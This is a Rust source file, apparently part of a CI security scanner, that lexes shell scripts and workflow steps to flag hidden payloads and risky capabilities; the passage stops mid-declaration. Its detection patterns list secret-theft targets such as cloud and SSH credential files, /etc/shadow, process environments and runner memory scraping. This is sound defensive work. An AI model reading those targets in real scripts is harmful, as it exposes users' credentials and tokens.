//! Capability detection for shell scripts (`run:` blocks, composite action steps).
//!
//! We use a small hand-written lexer instead of a full grammar. A scanner must behave
//! predictably on hostile input: tree-sitter-bash was observed to silently merge
//! several statements into one command on valid scripts, which an attacker could use
//! to hide a payload. This lexer only needs to find commands, their arguments,
//! pipelines, redirections and nested scripts (`$(…)`, `<(…)`, groups, heredocs,
//! `bash -c`, `eval`). Regex backstops over the raw text catch what it misses.

use std::collections::{HashMap, HashSet};
use std::sync::{Arc, LazyLock};

use regex::Regex;

use crate::finding::{Capability, Severity, one_line};
use crate::repo::RepoView;

mod downloads;
pub use downloads::{Called, Downloads};

const MAX_DEPTH: usize = 6;
const MAX_SCRIPT_CHARS: usize = 512 * 1024;

#[derive(Debug, Clone)]
pub struct ShellHit {
    pub rule: &'static str,
    pub severity: Severity,
    pub capability: Capability,
    /// 0-based line within the analyzed script.
    pub line: usize,
    pub title: String,
    pub evidence: String,
    pub reasons: Vec<String>,
    /// What makes this the same finding in two versions of a script.
    pub key: String,
    /// Other files that take part: where a download is written, and where it is run.
    pub places: Vec<(String, usize)>,
}

#[derive(Debug, Default, Clone)]
pub struct ShellContext {
    /// Environment variable names known (from the workflow) to carry secrets or tokens.
    pub sensitive_vars: HashSet<String>,
    /// Environment variables with a constant value, and `inputs.NAME` for the inputs of a
    /// local action.
    pub env: HashMap<String, String>,
    /// The repository the script belongs to, to follow calls to its other files.
    pub repo: Arc<RepoView>,
    /// The file the script is in, and the directory it runs in (from the repository root).
    pub file: String,
    pub cwd: String,
}

impl ShellContext {
    /// For commands in `file` that run from the repository root.
    pub fn in_file(repo: &Arc<RepoView>, file: &str) -> Self {
        ShellContext {
            repo: repo.clone(),
            file: file.to_string(),
            ..Default::default()
        }
    }

    /// For commands in `file` that run in its directory (makefiles, `package.json`).
    pub fn in_dir_of(repo: &Arc<RepoView>, file: &str) -> Self {
        ShellContext {
            cwd: file.rsplit_once('/').map_or("", |(d, _)| d).to_string(),
            ..Self::in_file(repo, file)
        }
    }
}

/// Is this a shell script, judged by its name or its first line?
pub fn is_shell(path: &str, text: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    let name = lower.rsplit('/').next().unwrap_or(&lower);
    let ext = name.rsplit_once('.').map(|(_, e)| e).unwrap_or("");
    matches!(ext, "sh" | "bash" | "zsh" | "ksh" | "command")
        || (!name.contains('.')
            && text.lines().next().is_some_and(|l| {
                l.starts_with("#!")
                    && ["sh", "bash", "zsh", "dash", "ksh"].iter().any(|s| {
                        l.ends_with(s)
                            || l.contains(&format!("/{s} "))
                            || l.contains(&format!("env {s}"))
                    })
            }))
}

/// The part of a script that is analyzed.
fn truncated(script: &str) -> &str {
    let mut end = script.len().min(MAX_SCRIPT_CHARS);
    while !script.is_char_boundary(end) {
        end -= 1;
    }
    &script[..end]
}

/// Only follow what a script downloads and runs, and what it calls (see
/// [`Downloads::called`]).
pub fn follow(script: &str, ctx: &ShellContext, downloads: &mut Downloads) -> Vec<ShellHit> {
    let mut an = Analyzer::new(ctx);
    let text = an.substitute_exprs(truncated(script));
    an.follow_downloads(&text, ctx, downloads);
    an.apply_suppression(&text);
    an.finish()
}

/// Analyze a shell script. `${{ … }}` expressions are allowed and are treated as opaque
/// values whose sensitivity is judged from the expression text.
pub fn analyze(script: &str, ctx: &ShellContext) -> Vec<ShellHit> {
    analyze_with(script, ctx, &mut Downloads::default())
}

/// Like [`analyze`], for one of several scripts that share a file system. `downloads`
/// carries the files fetched by the earlier ones.
pub fn analyze_with(script: &str, ctx: &ShellContext, downloads: &mut Downloads) -> Vec<ShellHit> {
    let mut an = Analyzer::new(ctx);
    let mut script = script;
    if script.len() > MAX_SCRIPT_CHARS {
        an.hit(
            Hit::new(
                "U1",
                Severity::Medium,
                Capability::Unanalyzed,
                0,
                "Script too large to analyze fully",
            )
            .evidence(&format!("{} bytes", script.len())),
        );
        script = truncated(script);
    }
    let text = an.substitute_exprs(script);
    // Two collection passes so taint propagates through chains like A=$(cat x); B=$A.
    an.collect(&text, 0);
    an.collect(&text, 0);
    an.detect(&text, 0, false, 0);
    an.follow_downloads(&text, ctx, downloads);
    an.backstops(&text);
    an.apply_suppression(&text);
    an.finish()
}

/// The text of a YAML file without its keys, list dashes and quotes (`- run: |`,
/// `- "make test"`), so that commands in it can be read as shell. Keeps line numbers.
pub fn commands_in_yaml(text: &str) -> String {
    static MARKUP: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"^\s*(?:-\s+)*(?:[A-Za-z0-9_.-]+:(?:\s+|$)(?:[|>][-+0-9]*\s*$)?)?")
            .expect("regex")
    });
    text.lines()
        .map(|l| {
            let l = MARKUP.replace(l, "");
            let t = l.trim_end();
            for q in ['"', '\''] {
                if let Some(inner) = t.strip_prefix(q).and_then(|t| t.strip_suffix(q)) {
                    return if q == '"' {
                        inner.replace("\\\"", "\"")
                    } else {
                        inner.replace("''", "'")
                    };
                }
            }
            l.into_owned()
        })
        .collect::<Vec<_>>()
        .join("\n")
}

// ---------------------------------------------------------------------------------------
// Lexer
// ---------------------------------------------------------------------------------------

#[derive(Debug, Default, Clone)]
struct Word {
    text: String,
    subs: Vec<String>,
    /// Built from `$'\xNN'`-style escapes: a common way to hide a command name.
    escaped: bool,
}

#[derive(Debug, Default, Clone)]
struct Redirect {
    op: String,
    target: String,
    /// Body of a heredoc / here-string fed to the command's stdin.
    stdin_text: Option<String>,
}

impl Redirect {
    fn writes_stdout(&self) -> bool {
        let op = self.op.trim_start_matches(|c: char| c.is_ascii_digit());
        (op.starts_with('>') || op.starts_with("&>"))
            && !op.ends_with('&')
            && !self.target.starts_with('&')
    }
}

#[derive(Debug, Default, Clone)]
struct Cmd {
    words: Vec<Word>,
    redirects: Vec<Redirect>,
    group: Option<Vec<Pipeline>>,
    /// `group` is the body of a definition of this function.
    function: Option<String>,
    /// Not a command, but (one line of) the value of this array: `NAME=( … )`.
    array: Option<String>,
    /// Not a command, but a pattern of a `case`: `a | b)`.
    pattern: bool,
    /// May not run: inside `if`, `case` or a loop, or after `&&` or `||`.
    conditional: bool,
    line: usize,
}

impl Cmd {
    fn is_empty(&self) -> bool {
        self.words.is_empty() && self.group.is_none() && self.redirects.is_empty()
    }

    fn all_subs(&self) -> impl Iterator<Item = &String> {
        self.words.iter().flat_map(|w| w.subs.iter())
    }
}

#[derive(Debug, Default, Clone)]
struct Pipeline {
    elems: Vec<Cmd>,
    line: usize,
    start: usize,
    end: usize,
}

/// Heredoc bodies keyed by (line of the `<<` operator, delimiter).
type Heredocs = HashMap<(usize, String), String>;

struct Lexer<'h> {
    c: Vec<char>,
    i: usize,
    line: usize,
    heredocs: &'h Heredocs,
    /// Name of the function whose body comes next.
    defining: Option<String>,
    /// The `function` keyword was just read.
    fn_keyword: bool,
    /// Name of the array whose values are being read.
    array: Option<String>,
    /// How many `if`, `case`, loops and conditional groups are open.
    conditions: usize,
    /// The command after `&&` or `||` is being read.
    after_operator: bool,
}

const PREFIX_KEYWORDS: &[&str] = &[
    "if", "then", "else", "elif", "do", "while", "until", "!", "function",
];
const END_KEYWORDS: &[&str] = &["fi", "done", "esac", "}", ";;"];

impl<'h> Lexer<'h> {
    fn new(src: &str, heredocs: &'h Heredocs) -> Self {
        Lexer {
            c: src.chars().collect(),
            i: 0,
            line: 0,
            heredocs,
            defining: None,
            fn_keyword: false,
            array: None,
            conditions: 0,
            after_operator: false,
        }
    }

    fn peek(&self) -> Option<char> {
        self.c.get(self.i).copied()
    }

    fn peek_at(&self, k: usize) -> Option<char> {
        self.c.get(self.i + k).copied()
    }

    fn bump(&mut self) -> Option<char> {
        let ch = self.peek()?;
        self.i += 1;
        if ch == '\n' {
            self.line += 1;
        }
        Some(ch)
    }

    fn skip_blanks(&mut self) {
        loop {
            match self.peek() {
                Some(' ' | '\t' | '\r') => {
                    self.bump();
                }
                Some('\\') if self.peek_at(1) == Some('\n') => {
                    self.bump();
                    self.bump();
                }
                _ => break,
            }
        }
    }

    fn fd_redirect_ahead(&self) -> bool {
        let mut k = 0;
        while self.peek_at(k).is_some_and(|c| c.is_ascii_digit()) {
            k += 1;
        }
        k > 0 && k <= 2 && matches!(self.peek_at(k), Some('<' | '>'))
    }

    fn parse_list(&mut self, term: Option<char>, depth: usize) -> Vec<Pipeline> {
        let mut out = Vec::new();
        let mut pl = Pipeline {
            line: self.line,
            start: self.i,
            ..Default::default()
        };
        let mut cmd = Cmd {
            line: self.line,
            ..Default::default()
        };
        // `(` seen in the middle of a command, as in `time (make)` or `NAME=(…)`.
        let mut open = 0usize;
        loop {
            self.skip_blanks();
            let Some(ch) = self.peek() else { break };
            let at_start = cmd.is_empty();
            match ch {
                '#' => {
                    while self.peek().is_some_and(|c| c != '\n') {
                        self.bump();
                    }
                }
                '\n' | ';' => {
                    let end = self.i;
                    self.bump();
                    // `a &&` can be followed by a line break.
                    self.after_operator &= ch == '\n' && at_start && pl.elems.is_empty();
                    if ch == ';' && self.peek() == Some(';') {
                        self.bump();
                    }
                    self.flush_pipeline_at(&mut cmd, &mut pl, &mut out, end);
                }
                '&' if self.peek_at(1) == Some('>') => self.parse_redirect(&mut cmd, depth),
                '&' => {
                    let end = self.i;
                    self.bump();
                    self.after_operator = self.peek() == Some('&');
                    if self.after_operator {
                        self.bump();
                    }
                    self.flush_pipeline_at(&mut cmd, &mut pl, &mut out, end);
                }
                '|' => {
                    let end = self.i;
                    self.bump();
                    if self.peek() == Some('|') {
                        self.bump();
                        self.after_operator = true;
                        self.flush_pipeline_at(&mut cmd, &mut pl, &mut out, end);
                    } else {
                        if self.peek() == Some('&') {
                            self.bump();
                        }
                        Self::flush_cmd(&mut cmd, &mut pl, self.line);
                    }
                }
                '(' if at_start && depth < MAX_DEPTH => {
                    self.mark_start(&mut cmd, &mut pl);
                    self.bump();
                    cmd.function = self.defining.take();
                    cmd.group = Some(self.parse_group(')', cmd.conditional, depth));
                }
                '{' if (at_start || (cmd.words.len() == 1 && self.defining.is_some()))
                    && depth < MAX_DEPTH
                    && matches!(self.peek_at(1), Some(' ' | '\t' | '\n' | '\r')) =>
                {
                    if !at_start {
                        // `function name {`
                        self.flush_pipeline(&mut cmd, &mut pl, &mut out);
                    }
                    self.mark_start(&mut cmd, &mut pl);
                    self.bump();
                    cmd.function = self.defining.take();
                    cmd.group = Some(self.parse_group('}', cmd.conditional, depth));
                }
                ')' => {
                    self.bump();
                    if open > 0 || self.array.is_some() {
                        open = open.saturating_sub(1);
                    } else if term != Some(')') {
                        cmd.pattern = true;
                        pl.elems.iter_mut().for_each(|c| c.pattern = true);
                    }
                    self.flush_pipeline(&mut cmd, &mut pl, &mut out);
                    self.array = None;
                    if term == Some(')') {
                        return out;
                    }
                }
                '(' => {
                    self.bump();
                    let end = self.i;
                    self.skip_blanks();
                    if self.peek() == Some(')') && cmd.words.len() == 1 && pl.elems.is_empty() {
                        // `name() { … }`
                        self.defining = Some(cmd.words[0].text.clone());
                        self.bump();
                    } else {
                        open += 1;
                    }
                    let array = cmd.words.last().and_then(|w| w.text.strip_suffix('='));
                    self.array = array.map(|n| n.trim_end_matches('+').to_string());
                    self.flush_pipeline_at(&mut cmd, &mut pl, &mut out, end);
                }
                '}' if at_start && term == Some('}') => {
                    self.bump();
                    self.flush_pipeline(&mut cmd, &mut pl, &mut out);
                    return out;
                }
                '<' | '>' if self.peek_at(1) == Some('(') => {
                    self.mark_start(&mut cmd, &mut pl);
                    let w = self.parse_word(depth);
                    cmd.words.push(w);
                }
                '<' | '>' => self.parse_redirect(&mut cmd, depth),
                c if c.is_ascii_digit() && self.fd_redirect_ahead() => {
                    while self.peek().is_some_and(|c| c.is_ascii_digit()) {
                        self.bump();
                    }
                    self.parse_redirect(&mut cmd, depth);
                }
                _ => {
                    self.mark_start(&mut cmd, &mut pl);
                    let w = self.parse_word(depth);
                    if cmd.is_empty() {
                        let named = std::mem::take(&mut self.fn_keyword);
                        self.defining = named.then(|| w.text.clone());
                        self.fn_keyword = !named && w.text == "function";
                        match w.text.as_str() {
                            "if" | "case" | "for" | "while" | "until" | "select" => {
                                self.conditions += 1;
                            }
                            "fi" | "esac" | "done" => {
                                self.conditions = self.conditions.saturating_sub(1);
                            }
                            _ => {}
                        }
                    }
                    if cmd.words.is_empty()
                        && cmd.group.is_none()
                        && (PREFIX_KEYWORDS.contains(&w.text.as_str())
                            || END_KEYWORDS.contains(&w.text.as_str()))
                    {
                        continue;
                    }
                    cmd.words.push(w);
                }
            }
        }
        self.flush_pipeline(&mut cmd, &mut pl, &mut out);
        out
    }

    fn parse_group(&mut self, close: char, conditional: bool, depth: usize) -> Vec<Pipeline> {
        let outer = (self.conditions, self.after_operator);
        self.conditions += usize::from(conditional);
        self.after_operator = false;
        let out = self.parse_list(Some(close), depth + 1);
        (self.conditions, self.after_operator) = outer;
        out
    }

    fn mark_start(&self, cmd: &mut Cmd, pl: &mut Pipeline) {
        if cmd.is_empty() {
            cmd.line = self.line;
            cmd.array.clone_from(&self.array);
            cmd.conditional = self.conditions > 0 || self.after_operator;
            if pl.elems.is_empty() {
                pl.line = self.line;
                pl.start = self.i;
            }
        }
    }

    fn flush_cmd(cmd: &mut Cmd, pl: &mut Pipeline, line: usize) {
        if !cmd.is_empty() {
            pl.elems.push(std::mem::take(cmd));
        }
        cmd.line = line;
    }

    fn flush_pipeline(&self, cmd: &mut Cmd, pl: &mut Pipeline, out: &mut Vec<Pipeline>) {
        self.flush_pipeline_at(cmd, pl, out, self.i);
    }

    /// Ends the current pipeline at `end` (the position of the separator that ended it).
    fn flush_pipeline_at(
        &self,
        cmd: &mut Cmd,
        pl: &mut Pipeline,
        out: &mut Vec<Pipeline>,
        end: usize,
    ) {
        Self::flush_cmd(cmd, pl, self.line);
        if !pl.elems.is_empty() {
            pl.end = end;
            out.push(std::mem::take(pl));
        }
        pl.line = self.line;
        pl.start = self.i;
    }

    fn parse_redirect(&mut self, cmd: &mut Cmd, depth: usize) {
        let line = self.line;
        let mut op = String::new();
        if self.peek() == Some('&') {
            op.push('&');
            self.bump();
        }
        while let Some(c @ ('<' | '>')) = self.peek() {
            if op.len() >= 3 {
                break;
            }
            op.push(c);
            self.bump();
        }
        match self.peek() {
            Some('-') if op == "<<" => {
                op.push('-');
                self.bump();
            }
            Some('|') if op.ends_with('>') => {
                op.push('|');
                self.bump();
            }
            Some('&') if matches!(op.as_str(), ">" | "<" | ">>") => {
                op.push('&');
                self.bump();
            }
            _ => {}
        }
        self.skip_blanks();
        if matches!(self.peek(), None | Some('\n' | ';' | '|' | '&' | ')')) {
            cmd.redirects.push(Redirect {
                op,
                ..Default::default()
            });
            return;
        }
        let w = self.parse_word(depth);
        if op.starts_with("<<") && op != "<<<" {
            let stdin_text = self.heredocs.get(&(line, w.text.clone())).cloned();
            cmd.redirects.push(Redirect {
                op,
                target: w.text,
                stdin_text,
            });
        } else if op == "<<<" {
            cmd.redirects.push(Redirect {
                op,
                target: String::new(),
                stdin_text: Some(w.text),
            });
        } else {
            // Substitutions inside a redirect target still run.
            if !w.subs.is_empty() {
                cmd.words.push(Word {
                    text: String::new(),
                    subs: w.subs.clone(),
                    escaped: false,
                });
            }
            cmd.redirects.push(Redirect {
                op,
                target: w.text,
                stdin_text: None,
            });
        }
    }

    fn parse_word(&mut self, depth: usize) -> Word {
        let mut w = Word::default();
        let start = self.i;
        if matches!(self.peek(), Some('<' | '>')) && self.peek_at(1) == Some('(') {
            self.bump();
            let inner = self.read_balanced();
            w.text = format!("<({inner})");
            w.subs.push(inner);
            return w;
        }
        while let Some(ch) = self.peek() {
            match ch {
                ' ' | '\t' | '\r' | '\n' | ';' | '&' | '|' | '<' | '>' | '(' | ')' => break,
                '\\' => {
                    self.bump();
                    match self.bump() {
                        Some('\n') | None => {}
                        Some(c) => w.text.push(c),
                    }
                }
                '\'' => {
                    self.bump();
                    while let Some(c) = self.bump() {
                        if c == '\'' {
                            break;
                        }
                        w.text.push(c);
                    }
                }
                '"' => {
                    self.bump();
                    self.parse_dquote(&mut w, depth);
                }
                '$' => self.parse_dollar(&mut w, depth),
                '`' => {
                    self.bump();
                    let inner = self.read_backtick();
                    w.text.push('`');
                    w.text.push_str(&inner);
                    w.text.push('`');
                    w.subs.push(inner);
                }
                _ => {
                    self.bump();
                    w.text.push(ch);
                }
            }
        }
        if self.i == start {
            // Never stall on an unexpected character.
            if let Some(c) = self.bump() {
                w.text.push(c);
            }
        }
        w
    }

    fn parse_dquote(&mut self, w: &mut Word, depth: usize) {
        while let Some(c) = self.peek() {
            match c {
                '"' => {
                    self.bump();
                    break;
                }
                '\\' => {
                    self.bump();
                    match self.bump() {
                        Some(n @ ('$' | '`' | '"' | '\\')) => w.text.push(n),
                        Some('\n') | None => {}
                        Some(n) => {
                            w.text.push('\\');
                            w.text.push(n);
                        }
                    }
                }
                '$' => self.parse_dollar(w, depth),
                '`' => {
                    self.bump();
                    let inner = self.read_backtick();
                    w.text.push('`');
                    w.text.push_str(&inner);
                    w.text.push('`');
                    w.subs.push(inner);
                }
                _ => {
                    self.bump();
                    w.text.push(c);
                }
            }
        }
    }

    fn parse_dollar(&mut self, w: &mut Word, depth: usize) {
        self.bump(); // '$'
        match self.peek() {
            Some('(') => {
                let inner = self.read_balanced();
                w.text.push_str("$(");
                w.text.push_str(&inner);
                w.text.push(')');
                w.subs.push(inner);
            }
            Some('{') => {
                let inner = self.read_balanced();
                w.text.push_str("${");
                w.text.push_str(&inner);
                w.text.push('}');
            }
            Some('\'') => {
                self.bump();
                let (s, escaped) = self.read_ansi_c();
                w.text.push_str(&s);
                w.escaped |= escaped;
            }
            Some('"') => {
                self.bump();
                self.parse_dquote(w, depth);
            }
            _ => w.text.push('$'),
        }
    }

    /// At an opening `(` or `{`: read to the matching close, quote-aware. Returns the inside.
    fn read_balanced(&mut self) -> String {
        let (open, close) = match self.peek() {
            Some('(') => ('(', ')'),
            Some('{') => ('{', '}'),
            _ => return String::new(),
        };
        self.bump();
        let mut depth = 1;
        let mut s = String::new();
        while let Some(c) = self.bump() {
            match c {
                '\\' => {
                    s.push(c);
                    if let Some(n) = self.bump() {
                        s.push(n);
                    }
                }
                '\'' => {
                    s.push(c);
                    while let Some(n) = self.bump() {
                        s.push(n);
                        if n == '\'' {
                            break;
                        }
                    }
                }
                '"' => {
                    s.push(c);
                    while let Some(n) = self.bump() {
                        s.push(n);
                        if n == '\\' {
                            if let Some(m) = self.bump() {
                                s.push(m);
                            }
                            continue;
                        }
                        if n == '"' {
                            break;
                        }
                    }
                }
                c if c == open => {
                    depth += 1;
                    s.push(c);
                }
                c if c == close => {
                    depth -= 1;
                    if depth == 0 {
                        break;
                    }
                    s.push(c);
                }
                _ => s.push(c),
            }
        }
        s
    }

    fn read_backtick(&mut self) -> String {
        let mut s = String::new();
        while let Some(c) = self.bump() {
            match c {
                '\\' => {
                    if let Some(n) = self.bump() {
                        s.push(n);
                    }
                }
                '`' => break,
                _ => s.push(c),
            }
        }
        s
    }

    /// `$'…'` ANSI-C quoting. Decodes the escapes attackers use to spell commands.
    fn read_ansi_c(&mut self) -> (String, bool) {
        let mut s = String::new();
        let mut escaped = false;
        while let Some(c) = self.bump() {
            match c {
                '\'' => break,
                '\\' => {
                    let Some(e) = self.bump() else { break };
                    match e {
                        'n' => s.push('\n'),
                        't' => s.push('\t'),
                        '\\' => s.push('\\'),
                        '\'' => s.push('\''),
                        '"' => s.push('"'),
                        'x' => {
                            let mut hex = String::new();
                            while hex.len() < 2
                                && self.peek().is_some_and(|c| c.is_ascii_hexdigit())
                            {
                                hex.extend(self.bump());
                            }
                            if let Ok(v) = u8::from_str_radix(&hex, 16) {
                                s.push(v as char);
                                escaped = true;
                            }
                        }
                        '0'..='7' => {
                            let mut oct = String::from(e);
                            while oct.len() < 3
                                && self.peek().is_some_and(|c| ('0'..='7').contains(&c))
                            {
                                oct.extend(self.bump());
                            }
                            if let Ok(v) = u8::from_str_radix(&oct, 8) {
                                s.push(v as char);
                                escaped = true;
                            }
                        }
                        other => {
                            s.push('\\');
                            s.push(other);
                        }
                    }
                }
                _ => s.push(c),
            }
        }
        (s, escaped)
    }
}

static HEREDOC: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"<<(-?)[ \t]*(?:'([^'\n]+)'|"([^"\n]+)"|\\?([A-Za-z_][A-Za-z0-9_]*))"#)
        .expect("regex")
});

/// Pull heredoc bodies out of the script (replacing them with blank lines so line
/// numbers are preserved). Bodies are returned keyed by (line of `<<`, delimiter).
fn extract_heredocs(script: &str) -> (String, Heredocs) {
    let lines: Vec<&str> = script.split('\n').collect();
    let mut out: Vec<String> = Vec::with_capacity(lines.len());
    let mut map = HashMap::new();
    let mut i = 0;
    while i < lines.len() {
        let line = lines[i];
        out.push(line.to_string());
        let mut pending = Vec::new();
        for caps in HEREDOC.captures_iter(line) {
            let Some(m) = caps.get(0) else { continue };
            if line[..m.start()].ends_with('<') {
                continue; // `<<<` here-string
            }
            let strip = caps.get(1).is_some_and(|g| g.as_str() == "-");
            let delim = caps
                .get(2)
                .or_else(|| caps.get(3))
                .or_else(|| caps.get(4))
                .map(|g| g.as_str().to_string())
                .unwrap_or_default();
            pending.push((delim, strip));
        }
        let start = i;
        i += 1;
        for (delim, strip) in pending {
            let mut body = String::new();
            while i < lines.len() {
                let l = lines[i];
                out.push(String::new());
                i += 1;
                let cmp = if strip { l.trim_start_matches('\t') } else { l };
                if cmp.trim_end() == delim {
                    break;
                }
                body.push_str(l);
                body.push('\n');
            }
            map.insert((start, delim), body);
        }
    }
    (out.join("\n"), map)
}

fn lex(text: &str) -> (Vec<Pipeline>, Vec<char>, Heredocs) {
    let (clean, heredocs) = extract_heredocs(text);
    let (pls, chars) = {
        let mut lx = Lexer::new(&clean, &heredocs);
        let pls = lx.parse_list(None, 0);
        (pls, lx.c)
    };
    (pls, chars, heredocs)
}

// ---------------------------------------------------------------------------------------
// Command views and facts
// ---------------------------------------------------------------------------------------

/// A command with wrappers (`sudo`, `env X=1`, `timeout 5`, …) and assignments stripped.
struct View<'a> {
    name: String,
    raw_name: &'a str,
    name_escaped: bool,
    args: Vec<&'a Word>,
    assigns: Vec<&'a Word>,
}

static ASSIGN: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^[A-Za-z_][A-Za-z0-9_]*\+?=").expect("regex"));

fn is_assignment(s: &str) -> bool {
    ASSIGN.is_match(s)
}

fn basename(s: &str) -> String {
    s.rsplit('/').next().unwrap_or(s).to_string()
}

fn view(cmd: &Cmd) -> Option<View<'_>> {
    let words = &cmd.words;
    let mut idx = 0;
    let mut assigns = Vec::new();
    loop {
        while idx < words.len() && is_assignment(&words[idx].text) {
            assigns.push(&words[idx]);
            idx += 1;
        }
        let w = words.get(idx)?;
        let name = basename(&w.text);
        let skip_opts = |idx: &mut usize, with_val: &[&str]| {
            while *idx < words.len() && words[*idx].text.starts_with('-') {
                let opt = words[*idx].text.as_str();
                *idx += 1;
                if with_val.contains(&opt) {
                    *idx += 1;
                }
            }
        };
        match name.as_str() {
            "sudo" | "doas" => {
                idx += 1;
                skip_opts(
                    &mut idx,
                    &["-u", "-g", "-C", "-h", "-p", "-U", "-r", "-t", "-D"],
                );
            }
            "env" => {
                let save = idx;
                idx += 1;
                while idx < words.len()
                    && (words[idx].text.starts_with('-') || is_assignment(&words[idx].text))
                {
                    if matches!(
                        words[idx].text.as_str(),
                        "-u" | "--unset" | "-C" | "--chdir"
                    ) {
                        idx += 1;
                    }
                    idx += 1;
                }
                if idx >= words.len() {
                    return Some(View {
                        name: "env".into(),
                        raw_name: &words[save].text,
                        name_escaped: words[save].escaped,
                        args: words[save + 1..].iter().collect(),
                        assigns,
                    });
                }
            }
            "nohup" | "exec" | "builtin" | "unbuffer" | "setsid" | "time" | "stdbuf" => {
                idx += 1;
                skip_opts(&mut idx, &["-a"]);
            }
            "command" => {
                if matches!(
                    words.get(idx + 1).map(|w| w.text.as_str()),
                    Some("-v" | "-V")
                ) {
                    return Some(View {
                        name,
                        raw_name: &w.text,
                        name_escaped: w.escaped,
                        args: words[idx + 1..].iter().collect(),
                        assigns,
                    });
                }
                idx += 1;
                skip_opts(&mut idx, &[]);
            }
            "nice" => {
                idx += 1;
                skip_opts(&mut idx, &["-n"]);
            }
            "timeout" => {
                idx += 1;
                skip_opts(&mut idx, &["-s", "-k", "--signal", "--kill-after"]);
                idx += 1; // duration
            }
            "xargs" => {
                idx += 1;
                skip_opts(&mut idx, &["-I", "-n", "-P", "-L", "-d", "-E", "-s", "-a"]);
            }
            _ => {
                return Some(View {
                    name,
                    raw_name: &w.text,
                    name_escaped: w.escaped,
                    args: words[idx + 1..].iter().collect(),
                    assigns,
                });
            }
        }
    }
}

const SHELLS: &[&str] = &["sh", "bash", "zsh", "dash", "ksh", "ash", "mksh"];

fn is_lang_interp(name: &str) -> bool {
    static PY: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"^python[0-9.]*$").expect("regex"));
    PY.is_match(name)
        || matches!(
            name,
            "perl"
                | "ruby"
                | "node"
                | "nodejs"
                | "php"
                | "pwsh"
                | "powershell"
                | "deno"
                | "bun"
                | "lua"
        )
}

fn is_interp(name: &str) -> bool {
    SHELLS.contains(&name) || is_lang_interp(name)
}

/// The inline-code flag for an interpreter (`-c`, `-e`, …), if it was used.
fn inline_code<'a>(v: &View<'a>) -> Option<&'a str> {
    let flags: &[&str] = if SHELLS.contains(&v.name.as_str()) || v.name.starts_with("python") {
        &["-c"]
    } else if matches!(v.name.as_str(), "pwsh" | "powershell") {
        &["-c", "-command", "-encodedcommand", "-enc", "-e", "-ec"]
    } else {
        &["-e", "--eval", "-p", "--print", "-r"]
    };
    let mut it = v.args.iter();
    while let Some(a) = it.next() {
        let lower = a.text.to_ascii_lowercase();
        if flags.contains(&lower.as_str()) {
            return it.next().map(|w| w.text.as_str());
        }
        // Combined short flags such as `bash -ec "…"`.
        if lower.starts_with('-')
            && !lower.starts_with("--")
            && lower.ends_with('c')
            && lower.len() <= 4
            && SHELLS.contains(&v.name.as_str())
        {
            return it.next().map(|w| w.text.as_str());
        }
    }
    None
}

/// Interpreter that executes whatever arrives on stdin.
fn reads_program_from_stdin(v: &View) -> bool {
    if v.name == "source" || v.name == "." {
        return v
            .args
            .first()
            .is_some_and(|a| a.text == "/dev/stdin" || a.text == "-");
    }
    if !is_interp(&v.name) || inline_code(v).is_some() {
        return false;
    }
    let positional: Vec<&str> = v
        .args
        .iter()
        .map(|a| a.text.as_str())
        .filter(|a| !a.starts_with('-') || *a == "-")
        .collect();
    positional.is_empty()
        || positional[0] == "-"
        || positional[0] == "/dev/stdin"
        || v.args.iter().any(|a| a.text == "-s")
}

/// Script file an interpreter (or `source`) is asked to run.
fn executed_file<'a>(v: &View<'a>) -> Option<&'a str> {
    if v.raw_name.starts_with("./") || v.raw_name.starts_with('/') {
        return Some(v.raw_name);
    }
    if !(is_interp(&v.name) || v.name == "source" || v.name == ".") || inline_code(v).is_some() {
        return None;
    }
    v.args
        .iter()
        .map(|a| a.text.as_str())
        .find(|a| !a.starts_with('-'))
}

fn is_decoder(v: &View) -> bool {
    let has = |f: &str| v.args.iter().any(|a| a.text == f);
    let short_has = |c: char| {
        v.args
            .iter()
            .any(|a| a.text.starts_with('-') && !a.text.starts_with("--") && a.text.contains(c))
    };
    match v.name.as_str() {
        "base64" | "base32" | "basenc" | "base58" => has("--decode") || short_has('d') || has("-D"),
        "xxd" => short_has('r'),
        "openssl" => has("-d") && (has("enc") || has("base64") || has("-base64") || has("-a")),
        "uudecode" => true,
        _ => false,
    }
}

fn is_encoder(v: &View) -> bool {
    match v.name.as_str() {
        "base64" | "base32" | "basenc" | "xxd" | "openssl" => {
            !is_decoder(v)
                && (v.name != "openssl"
                    || v.args.iter().any(|a| a.text == "base64" || a.text == "enc"))
        }
        "od" | "hexdump" | "rev" => true,
        _ => false,
    }
}

static CRED_PATH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?:\.aws/credentials|\.aws/config\b|\.docker/config\.json|\.npmrc\b|\.pypirc\b|\.netrc\b",
        r"|\.git-credentials|\.kube/config\b|\.ssh/id_[A-Za-z0-9_]+|\.config/gcloud/|application_default_credentials\.json",
        r"|\.azure/|\.vault-token|/etc/shadow",
        r"|/_temp/[^\s'\x22]*(?:secret|token|jwt|oidc|cred|key)",
        r"|RUNNER_TEMP\}?/[^\s'\x22]*(?:secret|token|jwt|oidc|cred|key)",
        r"|(?:^|/)\.git/config\b)"
    ))
    .expect("regex")
});

static PROC_ENVIRON: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"/proc/[^/\s]+/environ").expect("regex"));
static MEM_SCRAPE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"/proc/[^/\s]+/(?:mem|maps)\b|Runner\.Worker|"?isSecret"?\s*:\s*true|\bisSecret\b"#,
    )
    .expect("regex")
});
static OIDC: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"ACTIONS_ID_TOKEN_REQUEST_(?:URL|TOKEN)|getIDToken\b").expect("regex")
});
static VAULT_LOGIN_URL: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"/v1/auth/[^\s'\x22]*/login\b").expect("regex"));
static VAR_REF: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\$\{?([A-Za-z_][A-Za-z0-9_]*)").expect("regex"));
static SECRETY_NAME: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:^|_)(?:token|secret|secrets|passwd|password|pass|apikey|api_key|private_key|privatekey|credential|credentials|auth|pat|jwt|oidc|session|cookie)(?:_|$)")
        .expect("regex")
});
static EXPR_PLACEHOLDER: LazyLock<Regex> =
